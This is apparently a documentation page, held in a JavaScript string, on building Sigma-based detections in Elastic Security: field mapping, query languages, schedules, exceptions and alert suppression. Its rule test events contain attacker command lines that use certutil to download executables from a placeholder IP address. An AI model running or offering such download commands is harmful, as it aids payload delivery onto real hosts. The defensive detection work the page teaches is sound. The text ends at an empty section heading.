var e=`---
icon: elastic
title: Elastic
description: Set up Elastic Security for alerting, then ES|QL, EQL and Lucene on ECS data, rule schedules, actions, exceptions and where to run the rules.
badges: ["windows / process_creation", "windows / security", "look-back", "exceptions", "elastalert"]
---

In Elastic, Windows data arrives under ECS (Elastic Common Schema) names in one data stream per integration, rules come in three query languages, and they run in Kibana's detection engine or ElastAlert 2. Each choice changes what a converted Sigma rule matches.

> [!TIP] Page summary
> - Check the eight [alerting requirements](#alerting-setup) before blaming a rule.
> - Convert with the \`ecs_windows\` pipeline and replace \`from *\` with your data streams in a pipeline.
> - Pick the language by job: EQL for string matching and sequences, ES|QL for counts and hunts.
> - Pin pySigma-backend-elasticsearch 2.3.0 or later, and use \`.caseless\` fields for Lucene and KQL rules on Elastic Defend data.
> - Convert with \`-O loopback_time=4\`, then set the indices, timestamp override and action with [one \`jq\` step](#indices-override-and-actions) before import.
> - Keep lasting exclusions in Sigma filters, suppress noisy but correct rules on \`host.name\` and \`user.name\`, and mark \`low\` rules as building blocks.

## Elastic architecture

Elastic Agent collects and sends events, an ingest pipeline in Elasticsearch renames their fields, and Kibana's detection engine queries the stored result on a schedule. Matches become documents in an alerts index, and a connector sends them on.

<Flow title="From a host to an alert" mode="push" :steps="[
  { label: 'Elastic Agent', kind: 'service', sub: 'integration policy', etl: ['extract', 'buffer'], group: 'Host', icon: 'elastic' },
  { label: 'Ingest pipeline', kind: 'service', sub: 'renames to ECS', via: 'bulk API', etl: ['transform'], group: 'Elasticsearch', icon: 'elastic' },
  { label: 'Data stream', kind: 'store', sub: 'logs-windows.*', via: 'writes', etl: ['load'], group: 'Elasticsearch', icon: 'elastic' },
  { label: 'Detection rule', kind: 'service', sub: 'runs every 5 minutes', via: 'queries', accent: true, group: 'Kibana', icon: 'elastic' },
  { label: 'Connector', kind: 'action', sub: 'webhook, Slack, Jira', via: 'alerts' },
]" />

Elastic Defend is the exception, as it detects and blocks on the host itself. Its alerts arrive in \`logs-endpoint.alerts-*\`, and they reach the Alerts page only when the prebuilt [Endpoint Security rule](https://github.com/elastic/detection-rules/blob/main/rules/integrations/endpoint/elastic_endpoint_security.toml) is enabled to copy them there.

## Common layouts

Elastic publishes one [reference architecture](https://www.elastic.co/docs/deploy-manage/reference-architectures) that suits security data, and a set of [ingest architectures](https://www.elastic.co/docs/manage-data/ingest/ingest-reference-architectures) to feed it.

| Published layout | Choose it when |
|---|---|
| [Hot/frozen cluster](https://www.elastic.co/docs/deploy-manage/reference-architectures/hotfrozen-high-availability) across three availability zones | You keep months of logs. Rules search the hot tier, which has replicas |
| Elastic Agent straight to Elasticsearch | Hosts can reach the cluster. Start here |
| Elastic Agent to [Logstash](https://www.elastic.co/docs/manage-data/ingest/ingest-reference-architectures/agent-ls) to Elasticsearch | You need a disk queue, extra enrichment or a second destination |
| Elastic Agent to [Kafka](https://www.elastic.co/docs/manage-data/ingest/ingest-reference-architectures/agent-kafka-es) to Elasticsearch | Your company already runs Kafka as its message bus |

### Layouts to avoid

| Layout | Effect on detections | Replacement |
|---|---|---|
| One Elasticsearch node | A failure stops every rule and can lose data. Elastic [advises against it](https://www.elastic.co/docs/deploy-manage/production-guidance/availability-and-resilience/resilience-in-small-clusters) in production | Two data nodes and a tiebreaker, the smallest layout Elastic calls suitable |
| Two Elasticsearch nodes | The cluster survives the loss of one particular node only | Add the tiebreaker node |
| One Kibana instance | Rules run inside Kibana, so they stop whenever it restarts | A second instance, which [shares the rule queue](https://www.elastic.co/docs/deploy-manage/production-guidance/kibana-task-manager-scaling-considerations) and raises capacity |
| Several ElastAlert replicas with the same rules | Every match alerts once per replica | [One instance per set of rules](#elastalert-or-elastic-security) |

### Elastic on Kubernetes

[Elastic Cloud on Kubernetes](https://www.elastic.co/docs/deploy-manage/deploy/cloud-on-k8s) (ECK) is Elastic's operator for Elasticsearch, Kibana, Elastic Agent and Logstash. It handles rolling upgrades and TLS certificates, and it [generates the encryption keys](https://www.elastic.co/docs/deploy-manage/deploy/cloud-on-k8s/k8s-kibana-advanced-configuration) that Kibana instances have to share. Back up that secret, because the API keys stored with your rules can't be read without it. ECK comes in a Basic and an Enterprise tier.

## Alerting setup

A converted rule alerts only when all eight of these are in place.

| Requirement | Where it is set | When it is missing |
|---|---|---|
| Detections are [turned on](https://www.elastic.co/docs/solutions/security/detect-and-alert/turn-on-detections) | [Kibana and Elasticsearch settings](#turn-on-detections), then one visit per space | The Alerts page says "Let's set up your detection engine" |
| Integrations collect the logs | The agent policy: System for the Security log, Windows for Sysmon and PowerShell, or Elastic Defend | The data stream doesn't exist, and the rule's last response is **Warning** |
| The rule searches those streams | \`index\` in the rule, or \`FROM\` in [ES\\|QL](#data-streams) | It succeeds with no alerts, or reads the whole cluster |
| The rule's last editor may read them | That user's [role](https://www.elastic.co/docs/solutions/security/detect-and-alert/detections-privileges), as the rule runs on an API key with a copy of their rights | A warning about read privileges, or no alerts |
| The window is wider than the ingest delay | [Interval, look-back and timestamp override](#interval-and-look-back) | Late events are skipped |
| Data stays hot for a day | The lifecycle policy, with [at least 24 hours](https://www.elastic.co/docs/solutions/security/detect-and-alert/set-rule-data-sources) in the hot tier | Slow or failed runs once data moves to cold or frozen |
| An action is attached | A connector, plus [\`actions\` in the rule](#indices-override-and-actions) | Alerts wait in Kibana until somebody opens the page |
| Failed runs raise an alarm | The [Rule Monitoring tab](https://www.elastic.co/docs/solutions/security/detect-and-alert/monitor-rule-executions) and the [execution check](/docs/detection-as-code/deployment#rule-executed) | A failed rule looks the same as a quiet one |

> [!WARNING] The last person to save a rule lends it their rights
> On Elastic Stack, saving a rule creates an API key from the editor's current privileges. If someone without access to \`logs-endpoint.*\` fixes a typo, the rule keeps running and stops matching. Import rules from CI as one service user whose role can read every source stream and use the connectors, and have that user save the rule again after its role changes. Turning a rule off and on [doesn't refresh the key](https://www.elastic.co/docs/troubleshoot/security/detection-rules).

### Turn on detections

Elastic Cloud needs only the visit to **Detection rules (SIEM)** by a user with enough rights, and Serverless has detections on from the start. A self-managed cluster also needs HTTPS between Elasticsearch and Kibana and these settings.

\`\`\`yaml [kibana.yml]
xpack.encryptedSavedObjects.encryptionKey: '<at least 32 random characters>'
\`\`\`

\`\`\`yaml [elasticsearch.yml]
xpack.security.enabled: true
\`\`\`

Keep the encryption key in your secret store and use the same one on every Kibana node. After changing it, restart every detection rule, as Elastic's setup page asks. Repeat the visit to the rules page in each Kibana space that will hold rules.

### Custom ingest pipelines

Elastic's counterpart to Splunk's [props and transforms](/docs/splunk#props-and-transforms) is the ingest pipeline. Leave an integration's own pipeline alone, as an upgrade replaces it. It calls a second pipeline named after the dataset with \`@custom\` on the end, if one exists. This one tags domain controllers, so a rule can filter on \`labels.tier\`.

\`\`\`json [Hand-written: PUT _ingest/pipeline/logs-system.security@custom]
{
  "processors": [
    {
      "set": {
        "field": "labels.tier",
        "value": "domain-controller",
        "if": "ctx.host?.name != null && ctx.host.name.startsWith('dc-')"
      }
    }
  ]
}
\`\`\`

A new field also needs a mapping in the component template of the same name. Elastic's [custom pipeline tutorial](https://www.elastic.co/docs/reference/fleet/data-streams-pipeline-tutorial) covers both, and [troubleshooting ingest pipelines](https://www.elastic.co/docs/troubleshoot/elasticsearch/troubleshoot-ingest-pipelines) shows how to add \`event.ingested\` to data from your own shippers.

## ECS fields

Elastic Agent stores Windows data under [Elastic Common Schema](https://www.elastic.co/docs/reference/ecs) names, so every conversion needs the \`ecs_windows\` pipeline. The common process fields map one to one.

| Sigma | ECS |
|---|---|
| \`Image\` | \`process.executable\` |
| \`CommandLine\` | \`process.command_line\` |
| \`OriginalFileName\` | \`process.pe.original_file_name\` |
| \`ParentImage\` | \`process.parent.executable\` |
| \`EventID\` (Security) | \`event.code\` |

Hand edits go wrong on Security log fields without an ECS name. \`LogonType\` stays under \`winlog.event_data\` as the string \`"3"\`, while the System integration also writes a readable \`winlog.logon.type\` (\`Network\`, \`NewCredentials\`), which Elastic's own rules query. Pick one per rule. \`event.code\` is a string too, so keep the quotes in \`event.code=="4625"\` or ES|QL rejects the comparison.

## Data streams

A converted ES|QL rule starts with \`from *\` and reads every index in the cluster. This pipeline names the streams for every \`process_creation\` rule at once.

\`\`\`sigma live targets="esql@ecs_windows"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`
\`\`\`yaml pipeline
name: Process data streams
priority: 100
allowed_backends:
  - esql
postprocessing:
  - id: process_streams
    type: replace
    pattern: '^from \\* metadata'
    replacement: 'from logs-windows.sysmon_operational-*, logs-endpoint.events.process-* metadata'
    rule_conditions:
      - type: logsource
        category: process_creation
\`\`\`

Add one postprocessing step per [log source](/docs/coverage/telemetry) category, using the streams your integrations write.

| Integration | Data stream | Sigma log source |
|---|---|---|
| Windows (Sysmon channel) | \`logs-windows.sysmon_operational-*\` | \`windows / process_creation\` and other Sysmon categories |
| System (Security channel) | \`logs-system.security-*\` | \`windows / security\` |
| Windows (forwarded events) | \`logs-windows.forwarded-*\` | \`windows / security\` through Windows Event Forwarding |
| Windows (PowerShell channel) | \`logs-windows.powershell_operational-*\` | \`windows / ps_script\` |
| Elastic Defend | \`logs-endpoint.events.process-*\` | \`windows / process_creation\` |

> [!WARNING] Overlaps and gaps
> A host running both Sysmon and Elastic Defend alerts twice, so pick one stream per group of hosts in the pipeline. Security events from Windows Event Forwarding go to \`logs-windows.forwarded-*\`, so a pipeline that names only \`logs-system.security-*\` misses every forwarded host.

## Three query languages

The certutil rule below converts to ES|QL, EQL and Lucene, and a fourth time to ES|QL with the Elastic Defend pipeline. Sigma promises that \`contains\` ignores case, so the uppercase test event is the one each output has to catch.

\`\`\`sigma live targets="esql@ecs_windows,eql@ecs_windows,lucene@ecs_windows,esql@ecs_windows+ecs_windows_elastic_defend" focus="7-9"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker downloads a payload with certutil typed in lowercase", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"},
  {"_expect": true, "_note": "An attacker downloads a payload with certutil typed in uppercase", "Image": "C:\\\\WINDOWS\\\\SYSTEM32\\\\CERTUTIL.EXE", "CommandLine": "CERTUTIL -URLCACHE -F http://203.0.113.5/a.exe a.exe"}
]
\`\`\`

Both events pass in the test engine, which follows Sigma, but the converted queries differ.

| Language | Use it for | Case-insensitive \`contains\` |
|---|---|---|
| ES\\|QL | Stats, hunting, rare values | Yes from backend 2.3.0, which wraps fields in \`to_lower\` and lowers the value. \`re\` stays case-sensitive unless you add \`\\|i\`. |
| EQL | Sequences (\`sequence by host.id\`) | Yes, with \`:\` and \`like~\`. |
| Lucene / KQL | Discover, dashboards, simple rules | Depends on the field's mapping. |

Pin the backend version in CI and keep an uppercase event in your tests, so a regression fails the build, as the [CI engines job](/docs/detection-as-code/deployment#run-it-in-the-siem) does in a real Elasticsearch. If you edit converted ES|QL by hand, keep the \`to_lower\` calls and write values in lowercase.

> [!FIELD] SigmaHQ, 2026
> [pySigma-backend-elasticsearch 2.3.0](https://pypi.org/project/pysigma-backend-elasticsearch/2.3.0/), released on 17 December 2026, made ES|QL output case-insensitive. Rules converted with 2.2.1 or earlier still compare raw fields, so reconvert and redeploy them. In [elastic/detection-rules](https://github.com/elastic/detection-rules), more than 80 hand-written rules call \`TO_LOWER\` for the same reason.

## Case sensitivity

Elasticsearch follows the field's mapping. A \`keyword\` field compares exact bytes, and a \`wildcard\` field, which Elastic Defend uses for \`process.command_line\`, is case-sensitive unless the query asks otherwise. So the Lucene output above would miss the uppercase event in a real cluster. ES|QL [\`LIKE\` and \`RLIKE\`](https://github.com/elastic/elasticsearch/blob/main/docs/reference/query-languages/esql/functions-operators/operators.md) treat even a \`text\` field as \`keyword\`, so the backend lowers both sides there.

The fourth target adds the \`ecs_windows_elastic_defend\` [pipeline](/docs/data-quality/field-mapping), which moves \`process.executable\` and the parent fields to their \`.caseless\` subfields. These are \`keyword\` fields with a \`lowercase\` normalizer, which Elasticsearch [applies](https://github.com/elastic/elasticsearch/blob/main/docs/reference/elasticsearch/mapping-reference/normalizer.md) to the search term in Lucene and KQL queries, so use them in those rules.

> [!WARNING] \`.caseless\` stops at 1,024 characters
> In the [Elastic Defend mapping](https://github.com/elastic/endpoint-package/blob/main/package/endpoint/data_stream/process/fields/fields.yml), \`process.command_line.caseless\` has \`ignore_above: 1024\`. A longer command line is stored in the main field but not in \`.caseless\`, so a query on \`.caseless\` doesn't see it. Encoded PowerShell often runs past that length.

## Rule types

Decide the Kibana rule type first, as a query written for one type rarely moves to another.

| You want to find | Rule type | Sigma source |
|---|---|---|
| A known value or pattern | Custom query | Any rule, \`lucene\` target |
| Events in order, or an expected event that does not arrive | EQL | Rules and some correlations, \`eql\` target |
| Counts or computed values | ES\\|QL | Rules and count correlations, \`esql\` target |
| A burst of volume | Threshold | Hand-built from a correlation |
| A value seen for the first time | New terms | No Sigma equivalent |

> [!TIP] Turn a noisy Sigma rule into a new terms rule
> Convert the rule to \`lucene\`, paste the query into a new terms rule, and set \`new_terms_fields\` to \`["host.id", "user.name"]\` with \`history_window_start: now-30d\`. A certutil rule that fires daily then alerts only when a user runs it on a host for the first time in 30 days. The [new terms guide](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/new-terms.md) allows up to three fields and warns against absolute dates. Keep high-cardinality fields such as \`process.command_line\` out, or every event looks new.

EQL sequences catch behaviour whose strings you can't predict. Five failed logons followed by a success takes three lines.

\`\`\`eql [EQL: failed logons, then a success]
sequence by user.name with maxspan=10m
  [authentication where event.outcome == "failure"] with runs=5
  [authentication where event.outcome == "success"]
\`\`\`

## Counting failed logons

The correlation below counts failed logons per source address and fires at 20 in ten minutes. Before reading on, look at the events and try to fix the base rule so that only remote logon failures are counted.

\`\`\`sigma live tutorial targets="lucene@ecs_windows,esql@ecs_windows,eql@ecs_windows" focus="7-9"
title: Failed logon
id: 5b7c2d91-3e4f-4a6b-8c9d-0e1f2a3b4c5d
name: failed_remote_logon
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
  condition: selection
---
title: Many failed logons from one source
correlation:
  type: event_count
  rules:
    - failed_remote_logon
  group-by:
    - IpAddress
  timespan: 10m
  condition:
    gte: 20
level: medium
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "A remote client fails a network logon as alice", "EventID": 4625, "LogonType": 3, "TargetUserName": "alice", "IpAddress": "203.0.113.5"},
  {"_expect": true, "_note": "A remote client fails an RDP logon as bob", "EventID": 4625, "LogonType": 10, "TargetUserName": "bob", "IpAddress": "198.51.100.7"},
  {"_expect": false, "_note": "The backup service account fails a service logon", "EventID": 4625, "LogonType": 5, "TargetUserName": "svc_backup", "IpAddress": "-"},
  {"_expect": false, "_note": "Carol mistypes her password at the local console", "EventID": 4625, "LogonType": 2, "TargetUserName": "carol", "IpAddress": "127.0.0.1"}
]
\`\`\`
\`\`\`json replay
[
  {"note": "One address fails twenty network logons in five minutes", "alert": true, "every": "15s", "events": [
    {"_times": 20, "EventID": 4625, "LogonType": 3, "TargetUserName": "alice", "IpAddress": "203.0.113.5"}
  ]},
  {"note": "A service retries a stale password forty times", "alert": false, "every": "10s", "events": [
    {"_times": 40, "EventID": 4625, "LogonType": 5, "TargetUserName": "svc_backup", "IpAddress": "-"}
  ]}
]
\`\`\`

> [!SUCCESS]- Show the answer
> \`EventID: 4625\` counts every failed logon, including a service retrying a stale password with no remote source, so a busy file server can reach 20 on its own. Restrict the base rule to network (type 3) and remote interactive (type 10) logons.

\`\`\`sigma live targets="lucene@ecs_windows,esql@ecs_windows,eql@ecs_windows" focus="7-12"
title: Failed remote logon
id: 5b7c2d91-3e4f-4a6b-8c9d-0e1f2a3b4c5d
name: failed_remote_logon
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
    LogonType:
      - 3
      - 10
  condition: selection
---
title: Many failed logons from one source
correlation:
  type: event_count
  rules:
    - failed_remote_logon
  group-by:
    - IpAddress
  timespan: 10m
  condition:
    gte: 20
level: medium
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "A remote client fails a network logon as alice", "EventID": 4625, "LogonType": 3, "TargetUserName": "alice", "IpAddress": "203.0.113.5"},
  {"_expect": true, "_note": "A remote client fails an RDP logon as bob", "EventID": 4625, "LogonType": 10, "TargetUserName": "bob", "IpAddress": "198.51.100.7"},
  {"_expect": false, "_note": "The backup service account fails a service logon", "EventID": 4625, "LogonType": 5, "TargetUserName": "svc_backup", "IpAddress": "-"},
  {"_expect": false, "_note": "Carol mistypes her password at the local console", "EventID": 4625, "LogonType": 2, "TargetUserName": "carol", "IpAddress": "127.0.0.1"}
]
\`\`\`
\`\`\`json replay
[
  {"note": "One address fails twenty network logons in five minutes", "alert": true, "every": "15s", "events": [
    {"_times": 20, "EventID": 4625, "LogonType": 3, "TargetUserName": "alice", "IpAddress": "203.0.113.5"}
  ]},
  {"note": "A service retries a stale password forty times", "alert": false, "every": "10s", "events": [
    {"_times": 40, "EventID": 4625, "LogonType": 5, "TargetUserName": "svc_backup", "IpAddress": "-"}
  ]}
]
\`\`\`

The three targets count in different ways.

| Target | Output | Catch |
|---|---|---|
| \`lucene\` | Query DSL with a \`terms\` aggregation and \`bucket_selector\` | A \`_search\` body for the Elasticsearch API |
| \`esql\` | Fixed ten-minute buckets with \`date_trunc\` | 12 failures at 10:08 and 8 at 10:11 do not reach 20 |
| \`eql\` | \`sequence by source.ip\` with \`runs=20\` | EQL [limits](https://github.com/elastic/elasticsearch/blob/main/docs/reference/query-languages/eql/eql-syntax.md) \`runs\` to 100 |

## Hunting with ES|QL

Hunt in Discover's ES|QL mode by stacking a behaviour on the field that should be boring and reading the rarest values. This hand-written query finds unusual parents of \`certutil.exe\` over two weeks. Parents on one or two hosts are leads, and the common ones are candidate exclusions. Once you have a lead, Timeline's [Correlation tab](https://github.com/elastic/docs-content/blob/main/solutions/security/investigate/timeline.md) runs EQL sequences next to the investigation's alerts.

\`\`\`esql [ES|QL: rare certutil parents (hand-written)]
from logs-endpoint.events.process-*, logs-windows.sysmon_operational-*
| where @timestamp > now() - 14 days
  and event.action in ("start", "Process creation")
  and to_lower(process.name) == "certutil.exe"
| stats runs = count(*), hosts = count_distinct(host.id) by process.parent.executable
| where hosts <= 2
| sort runs asc
\`\`\`

Elastic's own [hunts](https://github.com/elastic/detection-rules/tree/main/hunting) mostly use this shape. When a hunt finds a pattern you want an alert for, write it as a Sigma rule rather than saving the ES|QL, so it gets test events, a filter file and every backend.

## Interval and look-back

A rule that **Runs every** 5 minutes with 1 minute of **Additional look-back time** searches the last 6 minutes on each run, and the overlap doesn't produce duplicate alerts. Look-back covers a rule that starts late, but not an agent that was offline for 20 minutes, whose events arrive with an old \`@timestamp\`. For those [late events](/docs/time#late-events), set a **timestamp override** on \`event.ingested\`.

| Situation | What goes wrong | Fix |
|---|---|---|
| Rule runs 3 minutes late | Events in the gap are skipped | Look-back at least as long as typical delays |
| Agent offline for 20 minutes | Events arrive with old timestamps | Timestamp override on \`event.ingested\` |
| Kibana down for an hour | Every rule has a gap | [Fill rule gaps](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/fill-rule-gaps.md) manually or automatically |
| Aggregating ES\\|QL with long look-back | Overlap is counted twice | Keep look-back short, or suppress by the \`BY\` fields |

In [elastic/detection-rules](https://github.com/elastic/detection-rules/tree/main/rules/windows), 484 of the 505 Windows rules search \`now-9m\` on a 5 minute interval, and 444 set \`timestamp_override = "event.ingested"\`, while the converter's \`siem_rule\` formats default to 1 minute of look-back and no override, so set the schedule with backend options and add the override in the [next step](#indices-override-and-actions).

\`\`\`bash
sigma convert -t esql -p ecs_windows -f siem_rule_ndjson \\
  -O schedule_interval=5 -O loopback_time=4 rules/ > rules.ndjson
\`\`\`

**Max alerts per run** (\`max_signals\`, default 100) also limits each run, capped by the Kibana setting \`xpack.alerting.rules.run.alerts.max\` and, in ES|QL, the query's \`LIMIT\`. A rule matching thousands of hosts in a worm outbreak stops at 100, so raise it for the few rules that should fire fleet-wide, such as ransomware precursors.

## Indices, override and actions

The converter leaves three settings for you. Its Lucene and EQL rules search a default list of index patterns, no format sets a timestamp override, and every rule has \`"actions": []\`. Create the connector in Kibana first, then pass its ID to this filter, which finishes a file of \`process_creation\` rules.

\`\`\`jq [Hand-written: finish.jq]
.timestamp_override = "event.ingested"
| if has("index") then .index = $streams else . end
| .actions = [{
    id: $connector, action_type_id: ".webhook", group: "default",
    params: {body: "{\\"rule\\": \\"{{context.rule.name}}\\", \\"alerts\\": {{state.signals_count}}}"},
    frequency: {summary: true, notifyWhen: "onActiveAlert", throttle: null}
  }]
\`\`\`

\`\`\`bash
jq -c --arg connector "$CONNECTOR_ID" \\
  --argjson streams '["logs-windows.sysmon_operational-*", "logs-endpoint.events.process-*"]' \\
  -f finish.jq rules.ndjson > rules.ready.ndjson
\`\`\`

With \`summary: true\` the webhook gets one message per run that found something. Use \`summary: false\` for one per alert. An action added in the Kibana form is lost at the next deployment, as an import that overwrites a rule [replaces its actions](https://www.elastic.co/docs/solutions/security/detect-and-alert/manage-detection-rules) with the ones in the file. Actions also need a [paid tier](#elastalert-or-elastic-security).

## Converted rule fixes

Elastic's [prebuilt rules](https://github.com/elastic/detection-rules) handle edge cases the converter leaves to you, so copy these habits before import.

| Habit | Reason |
|---|---|
| Keep \`_id\` in ES\\|QL rules | Elastic deduplicates alerts by \`_id\`. \`KEEP\` or \`DROP\` without it can alert twice. Stack 9.4 adds \`METADATA _id\` at run time, while 9.3 and earlier need it in your \`FROM\`. \`STATS ... BY\` queries can't be deduplicated this way |
| Use \`:\`, \`in~\`, \`like~\` and \`regex~\` in hand-written EQL | They ignore case |
| List spellings in KQL, as in \`process.name:(CMD.EXE or Cmd.exe or cmd.exe)\` | Keyword fields compare with case |
| Use triple-quoted strings for paths in ES\\|QL \`LIKE\` | Backslash escapes both the pattern and the string literal |

This command, from Kibana's own [import script](https://github.com/elastic/kibana/blob/main/x-pack/solutions/security/plugins/security_solution/server/lib/detection_engine/scripts/import_rules.sh), loads the file. \`overwrite=true\` replaces rules that share a \`rule_id\`, so CI can run it on every merge.

\`\`\`bash
curl -u "$KIBANA_USER:$KIBANA_PASSWORD" -H 'kbn-xsrf: true' -H 'elastic-api-version: 2023-10-31' \\
  -X POST "$KIBANA_URL/api/detection_engine/rules/_import?overwrite=true" \\
  --form file=@rules.ready.ndjson
\`\`\`

## Exceptions or Sigma filters

Elastic [exceptions](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/add-manage-exceptions.md) live in Kibana, attached to a rule or a shared list, while Sigma [filters](/docs/filtering) live in Git and are merged into the query at conversion, so a reimport keeps them.

| | Elastic exception | Sigma filter |
|---|---|---|
| Stored in | Kibana | Git, next to the rules |
| Case | Case-sensitive | Ignores case, like any Sigma value |
| Wildcards | \`matches\` operator, on \`keyword\`, \`text\` or \`wildcard\` fields | \`endswith\`, \`contains\` and other modifiers |
| Visible in the query | No | Yes, as a \`NOT (...)\` clause |

In EQL rules, an exception is checked against every event in a sequence, so excluding one step disables the whole sequence for that value. In ES|QL rules, exceptions can't refer to fields created with \`EVAL\`. Treat exceptions as an inbox. Analysts add them during triage, and a weekly review moves the lasting ones into Sigma filters.

> [!TIP] Exclude by signer with a nested condition
> On Elastic Defend data, \`process.Ext.code_signature\` is an array, and Elastic lists it among the fields that need **Add nested condition**. As two flat conditions, \`subject_name\` and \`trusted: true\` can match different entries, so a file with your vendor's name on an untrusted signature next to another trusted one is excluded. Nest both, and do the same for the \`process.parent\`, \`dll\` and \`file\` variants.

### A filter that is too broad

This filter excludes a deployment agent that runs certutil, checking only the end of the parent path. Before reading on, try to tighten the filter so the third event alerts.

\`\`\`sigma live tutorial targets="esql@ecs_windows,lucene@ecs_windows,eql@ecs_windows" focus="2"
title: Certutil download
id: 2f8e6c1a-9b3d-4e7f-a5c2-1d0b9e8f7a6c
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker in jsmith's cmd shell downloads a payload with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "User": "CONTOSO\\\\jsmith", "CommandLine": "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"},
  {"_expect": false, "_note": "The deploy agent runs certutil as SYSTEM to fetch an internal package", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Deploy\\\\deploy-agent.exe", "User": "NT AUTHORITY\\\\SYSTEM", "CommandLine": "certutil -urlcache -f http://deploy.contoso.com/pkg.msi pkg.msi"},
  {"_expect": true, "_note": "An attacker runs certutil from a fake deploy-agent.exe in the Public folder", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Users\\\\Public\\\\deploy-agent.exe", "User": "CONTOSO\\\\jsmith", "CommandLine": "certutil -urlcache -f http://203.0.113.5/b.exe b.exe"}
]
\`\`\`
\`\`\`yaml filter focus="8"
title: Deployment agent downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 2f8e6c1a-9b3d-4e7f-a5c2-1d0b9e8f7a6c # Certutil download
  selection:
    ParentImage|endswith: '\\deploy-agent.exe'
  condition: not selection
\`\`\`

> [!SUCCESS]- Show the answer
> Anyone who can write a file can name it \`deploy-agent.exe\`, and \`endswith\` can't tell \`C:\\Users\\Public\` from \`C:\\Program Files\`. In Elastic the same mistake shows up as an exception on \`process.parent.name\`. Match the full path, which needs administrator rights to write to, and the account the agent runs as.

\`\`\`sigma live targets="esql@ecs_windows,lucene@ecs_windows,eql@ecs_windows" focus="2"
title: Certutil download
id: 2f8e6c1a-9b3d-4e7f-a5c2-1d0b9e8f7a6c
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker in jsmith's cmd shell downloads a payload with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "User": "CONTOSO\\\\jsmith", "CommandLine": "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"},
  {"_expect": false, "_note": "The deploy agent runs certutil as SYSTEM to fetch an internal package", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Deploy\\\\deploy-agent.exe", "User": "NT AUTHORITY\\\\SYSTEM", "CommandLine": "certutil -urlcache -f http://deploy.contoso.com/pkg.msi pkg.msi"},
  {"_expect": true, "_note": "An attacker runs certutil from a fake deploy-agent.exe in the Public folder", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Users\\\\Public\\\\deploy-agent.exe", "User": "CONTOSO\\\\jsmith", "CommandLine": "certutil -urlcache -f http://203.0.113.5/b.exe b.exe"}
]
\`\`\`
\`\`\`yaml filter focus="8-10"
title: Deployment agent downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 2f8e6c1a-9b3d-4e7f-a5c2-1d0b9e8f7a6c # Certutil download
  selection:
    ParentImage: 'C:\\Program Files\\Contoso\\Deploy\\deploy-agent.exe'
    User: 'NT AUTHORITY\\SYSTEM'
  condition: not selection
\`\`\`

The Lucene version compares the parent path with case, so a tool that reports \`C:\\PROGRAM FILES\\...\` would slip out of the exclusion and alert. On Elastic Defend data, the \`ecs_windows_elastic_defend\` pipeline moves that comparison to \`process.parent.executable.caseless\`.

## Alert suppression

A script that runs every minute on one host produces 1,440 identical alerts a day. [Alert suppression](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/alert-suppression.md) keeps one alert with a count per group of up to five fields (three before 9.2), per run or per time window, so prefer it to an exception for a noisy but correct rule. Group process rules by \`host.name\` and \`user.name\`, and on the free Basic licence, which has no suppression, use a narrow Sigma filter instead. Sort non-aggregating ES|QL rules by \`@timestamp\` ascending, so suppression still works when a run hits **Max alerts per run**.

## Building block rules

A [building block rule](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/about-building-block-rules.md) creates alerts that the Alerts table hides by default. They still count towards entity risk scores, and another rule can search them in \`.alerts-security.alerts-*\`, which is how Elastic handles weak signals. Sigma rules at \`low\` or \`informational\` level make natural building blocks. The converter writes both levels as \`low\` severity and doesn't set the flag, so this hand-written command adds it to every \`low\` rule before import.

\`\`\`bash
jq -c 'if .severity == "low" then . + {building_block_type: "default"} else . end' \\
  rules.ready.ndjson > rules.bb.ndjson
\`\`\`

Keep the downstream rule in Sigma too, as a [correlation](/docs/correlation#chaining-weak-signals) over the base rules, so the logic that combines the signals is reviewed alongside them.

## ElastAlert or Elastic Security

